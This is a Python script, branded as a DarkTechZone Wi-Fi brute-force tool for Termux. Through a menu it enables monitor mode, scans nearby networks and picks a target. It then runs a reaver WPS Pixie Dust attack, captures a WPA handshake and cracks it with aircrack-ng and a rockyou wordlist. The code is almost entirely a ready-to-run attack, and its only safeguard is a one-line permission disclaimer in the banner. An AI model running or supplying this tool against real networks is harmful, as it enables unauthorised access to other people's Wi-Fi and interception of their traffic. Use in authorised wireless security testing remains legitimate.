#!/usr/bin/env python3
# ============================================================
# DARKTECHZONE WIFI BRUTEFORCE TOOL v3.0
# Author: DarkTechZone
# Platform: Termux (requires root + external Wi-Fi adapter)
# ============================================================

import os
import sys
import time
import re
import signal
import subprocess
import shutil
import glob
from datetime import datetime
from colorama import Fore, Style, init

# Initialize colorama
init(autoreset=True)

# ============================================================
# BRANDING & BANNER
# ============================================================
BANNER = f"""
{Fore.RED}╔══════════════════════════════════════════════════════════════════╗
{Fore.RED}║                                                                  ║
{Fore.RED}║   {Fore.YELLOW}██████╗  █████╗ ██████╗ ██╗  ██╗████████╗███████╗  {Fore.RED}║
{Fore.RED}║   {Fore.YELLOW}██╔══██╗██╔══██╗██╔══██╗██║ ██╔╝╚══██╔══╝██╔════╝  {Fore.RED}║
{Fore.RED}║   {Fore.YELLOW}██║  ██║███████║██████╔╝█████╔╝    ██║   █████╗    {Fore.RED}║
{Fore.RED}║   {Fore.YELLOW}██║  ██║██╔══██║██╔══██╗██╔═██╗    ██║   ██╔══╝    {Fore.RED}║
{Fore.RED}║   {Fore.YELLOW}██████╔╝██║  ██║██║  ██║██║  ██╗   ██║   ███████╗  {Fore.RED}║
{Fore.RED}║   {Fore.YELLOW}╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚══════╝  {Fore.RED}║
{Fore.RED}║                                                                  ║
{Fore.RED}║        {Fore.CYAN}WiFi Brute‑Force Automation Tool v3.0{Fore.RED}               ║
{Fore.RED}║          {Fore.GREEN}Powered by DarkTechZone{Fore.RED}                         ║
{Fore.RED}║                                                                  ║
{Fore.RED}╚══════════════════════════════════════════════════════════════════╝
{Fore.WHITE}🔒 Use only on networks you own or have explicit permission to test.
{Fore.WHITE}⚠️  Unauthorized use is illegal. You are solely responsible.
"""

# ============================================================
# GLOBAL VARIABLES
# ============================================================
MON_INTERFACE = None
NETWORKS = []          # list of dicts: {bssid, essid, channel, signal, encryption}
SCAN_FILE = "/tmp/darkzone_scan"
HANDSHAKE_DIR = "/tmp/handshakes"

# ============================================================
# UTILITY FUNCTIONS
# ============================================================
def print_success(msg):
    print(f"{Fore.GREEN}✅ {msg}{Style.RESET_ALL}")

def print_error(msg):
    print(f"{Fore.RED}❌ {msg}{Style.RESET_ALL}")

def print_info(msg):
    print(f"{Fore.CYAN}ℹ️  {msg}{Style.RESET_ALL}")

def print_warning(msg):
    print(f"{Fore.YELLOW}⚠️  {msg}{Style.RESET_ALL}")

def run_cmd(cmd, capture=False, check=False):
    """Run a shell command, optionally capture output."""
    if capture:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        return result
    else:
        if check:
            subprocess.check_call(cmd, shell=True)
        else:
            subprocess.call(cmd, shell=True)

# ============================================================
# SYSTEM CHECKS
# ============================================================
def check_root():
    if os.geteuid() != 0:
        print_error("This tool must be run as root (sudo).")
        sys.exit(1)

def check_dependencies():
    required = ['airmon-ng', 'airodump-ng', 'reaver', 'aircrack-ng']
    missing = []
    for cmd in required:
        if shutil.which(cmd) is None:
            missing.append(cmd)
    if missing:
        print_error(f"Missing dependencies: {', '.join(missing)}")
        print_info("Install them with:")
        print(f"    pkg install aircrack-ng reaver")
        sys.exit(1)
    print_success("All dependencies found.")

def get_interface():
    """Return the first wireless interface (excluding loopback)."""
    result = run_cmd("iwconfig 2>/dev/null | grep -o '^[a-zA-Z0-9]*'", capture=True)
    interfaces = result.stdout.split()
    if not interfaces:
        print_error("No wireless interfaces found.")
        sys.exit(1)
    print_info(f"Available interfaces: {', '.join(interfaces)}")
    # Return the first one (usually wlan0)
    return interfaces[0]

# ============================================================
# MONITOR MODE CONTROL
# ============================================================
def enable_monitor(interface):
    global MON_INTERFACE
    print_info(f"Enabling monitor mode on {interface}...")
    # Kill interfering processes
    run_cmd("sudo airmon-ng check kill")
    # Start monitor mode
    result = run_cmd(f"sudo airmon-ng start {interface}", capture=True)
    if result.returncode != 0:
        print_error(f"Failed to enable monitor mode. Error:\n{result.stderr}")
        sys.exit(1)
    # Parse new interface name
    for line in result.stdout.split('\n'):
        if 'Interface' in line and 'PHY' in line:
            parts = line.split()
            for i, p in enumerate(parts):
                if p == 'Interface' and i+1 < len(parts):
                    MON_INTERFACE = parts[i+1]
                    break
    if not MON_INTERFACE:
        # fallback: assume wlan0mon
        MON_INTERFACE = f"{interface}mon"
    print_success(f"Monitor mode enabled on {MON_INTERFACE}")
    return MON_INTERFACE

def disable_monitor():
    global MON_INTERFACE
    if MON_INTERFACE:
        print_info("Disabling monitor mode...")
        run_cmd(f"sudo airmon-ng stop {MON_INTERFACE}")
        # Restart network manager (if installed)
        run_cmd("sudo service NetworkManager restart 2>/dev/null")
        print_success("Monitor mode disabled.")

# ============================================================
# SCANNING
# ============================================================
def scan_networks(duration=20):
    global NETWORKS, SCAN_FILE
    print_info(f"Scanning for nearby networks ({duration}s)...")
    csv_file = f"{SCAN_FILE}.csv"
    cmd = f"sudo airodump-ng {MON_INTERFACE} --output-format csv -w {SCAN_FILE}"
    proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    # Show countdown
    for i in range(duration, 0, -1):
        print(f"\r[*] Scanning... {i}s remaining", end="")
        time.sleep(1)
    print("\r[*] Scan complete. Processing...", end="")
    proc.terminate()
    time.sleep(2)
    run_cmd("sudo pkill airodump-ng")
    # Parse CSV
    NETWORKS = []
    csv_path = f"{SCAN_FILE}-01.csv"
    if not os.path.exists(csv_path):
        print("\n" + Fore.RED + "Scan file not found. Try again.")
        return
    with open(csv_path, 'r', encoding='utf-8', errors='ignore') as f:
        for line in f:
            if 'WPA' in line or 'WEP' in line or 'OPN' in line:
                parts = re.split(r',\s*', line.strip())
                if len(parts) >= 15:
                    bssid = parts[0]
                    channel = parts[3]
                    signal = parts[8] if parts[8] else "N/A"
                    encryption = parts[5] if parts[5] else "Unknown"
                    essid = parts[13] if len(parts) > 13 and parts[13] else "(hidden)"
                    if bssid and essid:
                        NETWORKS.append({
                            'bssid': bssid,
                            'essid': essid,
                            'channel': channel,
                            'signal': signal,
                            'encryption': encryption
                        })
    print(f"\n✅ Found {len(NETWORKS)} networks.")
    return NETWORKS

def display_networks():
    if not NETWORKS:
        print_warning("No networks available. Scan first.")
        return
    print("\n" + Fore.CYAN + "─────────────────────────────────────────────────────────────")
    print(Fore.YELLOW + " #  ESSID                     BSSID               Ch  Sig  Enc")
    print(Fore.CYAN + "─────────────────────────────────────────────────────────────")
    for i, net in enumerate(NETWORKS):
        essid = net['essid'][:24].ljust(24)
        bssid = net['bssid']
        ch = net['channel'].rjust(3)
        sig = (net['signal'] + 'dBm').rjust(4) if net['signal'] != 'N/A' else ' N/A'
        enc = net['encryption'][:4].ljust(4)
        print(f" {Fore.GREEN}{i+1:2}.{Fore.WHITE} {essid} {bssid} {ch} {sig} {enc}")
    print(Fore.CYAN + "─────────────────────────────────────────────────────────────")

def select_network():
    if not NETWORKS:
        print_warning("No networks. Scan first.")
        return None
    display_networks()
    while True:
        try:
            choice = input(f"{Fore.GREEN}[?] Select network number (or 0 to cancel): {Fore.WHITE}")
            num = int(choice)
            if num == 0:
                return None
            if 1 <= num <= len(NETWORKS):
                return NETWORKS[num-1]
            print_error("Invalid number.")
        except ValueError:
            print_error("Enter a number.")

# ============================================================
# ATTACK FUNCTIONS
# ============================================================
def attack_wps(target):
    print_info(f"Starting WPS attack on {target['essid']} ({target['bssid']})")
    print_info("Using reaver with Pixie Dust (-K 1) and brute‑force.")
    cmd = f"sudo reaver -i {MON_INTERFACE} -b {target['bssid']} -c {target['channel']} -vv -K 1 -N -d 2 -t 10"
    print(f"{Fore.CYAN}Command: {cmd}\n")
    # Run reaver – this will take a while
    subprocess.call(cmd, shell=True)
    print_info("Attack finished.")

def capture_handshake(target):
    print_info(f"Capturing handshake for {target['essid']} ({target['bssid']})")
    # Create directory for handshakes
    os.makedirs(HANDSHAKE_DIR, exist_ok=True)
    bssid_clean = target['bssid'].replace(':', '_')
    capture_file = f"{HANDSHAKE_DIR}/handshake_{bssid_clean}"
    cmd = f"sudo airodump-ng -c {target['channel']} --bssid {target['bssid']} -w {capture_file} {MON_INTERFACE}"
    print_info(f"Running: {cmd}")
    print_warning("Press Ctrl+C when handshake is captured.")
    # Run airodump-ng with signal handling
    proc = subprocess.Popen(cmd, shell=True)
    try:
        proc.wait()
    except KeyboardInterrupt:
        print_info("Capture interrupted by user.")
        proc.terminate()
        time.sleep(2)
    # Check for handshake file
    cap_file = f"{capture_file}-01.cap"
    if os.path.exists(cap_file):
        print_success(f"Handshake captured: {cap_file}")
        return cap_file
    else:
        print_error("Handshake not captured.")
        return None

def crack_handshake(cap_file):
    if not cap_file or not os.path.exists(cap_file):
        print_error("Cap file not found.")
        return
    wordlist = input(f"{Fore.GREEN}[?] Enter path to wordlist (default: /sdcard/rockyou.txt): {Fore.WHITE}")
    if not wordlist:
        wordlist = "/sdcard/rockyou.txt"
        if not os.path.exists(wordlist):
            print_error("Default wordlist not found. Please provide a path.")
            return
    if not os.path.exists(wordlist):
        print_error("Wordlist file not found.")
        return
    print_info(f"Cracking handshake with aircrack-ng using {wordlist}...")
    cmd = f"sudo aircrack-ng -w {wordlist} {cap_file}"
    subprocess.call(cmd, shell=True)

# ============================================================
# MENU SYSTEM
# ============================================================
def main_menu():
    while True:
        print("\n" + Fore.CYAN + "═══════════════════════════════════════════")
        print(Fore.YELLOW + "   DARKTECHZONE WIFI BRUTEFORCE MENU")
        print(Fore.CYAN + "═══════════════════════════════════════════")
        print(f"  {Fore.GREEN}1.{Fore.WHITE} Scan Networks")
        print(f"  {Fore.GREEN}2.{Fore.WHITE} Show Networks")
        print(f"  {Fore.GREEN}3.{Fore.WHITE} Attack WPS (Reaver + Pixie Dust)")
        print(f"  {Fore.GREEN}4.{Fore.WHITE} Capture Handshake")
        print(f"  {Fore.GREEN}5.{Fore.WHITE} Crack Handshake")
        print(f"  {Fore.GREEN}6.{Fore.WHITE} Re-scan Networks")
        print(f"  {Fore.GREEN}7.{Fore.WHITE} Exit")
        print(Fore.CYAN + "═══════════════════════════════════════════")
        choice = input(f"{Fore.GREEN}[?] Choose an option: {Fore.WHITE}")

        if choice == '1':
            scan_networks()
        elif choice == '2':
            display_networks()
        elif choice == '3':
            target = select_network()
            if target:
                attack_wps(target)
        elif choice == '4':
            target = select_network()
            if target:
                capture_handshake(target)
        elif choice == '5':
            cap_file = input(f"{Fore.GREEN}[?] Enter path to .cap file (or press Enter for last captured): {Fore.WHITE}")
            if not cap_file:
                # Find latest .cap in HANDSHAKE_DIR
                caps = glob.glob(f"{HANDSHAKE_DIR}/handshake_*.cap")
                if caps:
                    cap_file = sorted(caps, key=os.path.getmtime)[-1]
                    print_info(f"Using latest: {cap_file}")
                else:
                    print_error("No cap file found.")
                    continue
            crack_handshake(cap_file)
        elif choice == '6':
            scan_networks()
        elif choice == '7':
            print_warning("Exiting and cleaning up...")
            disable_monitor()
            print_success("Goodbye.")
            sys.exit(0)
        else:
            print_error("Invalid option.")

# ============================================================
# SIGNAL HANDLER
# ============================================================
def signal_handler(sig, frame):
    print(f"\n{Fore.YELLOW}[!] Interrupted. Cleaning up...")
    disable_monitor()
    sys.exit(0)

# ============================================================
# MAIN ENTRY POINT
# ============================================================
if __name__ == "__main__":
    print(BANNER)
    check_root()
    check_dependencies()
    # Get wireless interface
    interface = get_interface()
    # Enable monitor mode
    enable_monitor(interface)
    # Register signal handler
    signal.signal(signal.SIGINT, signal_handler)
    # Start menu
    main_menu()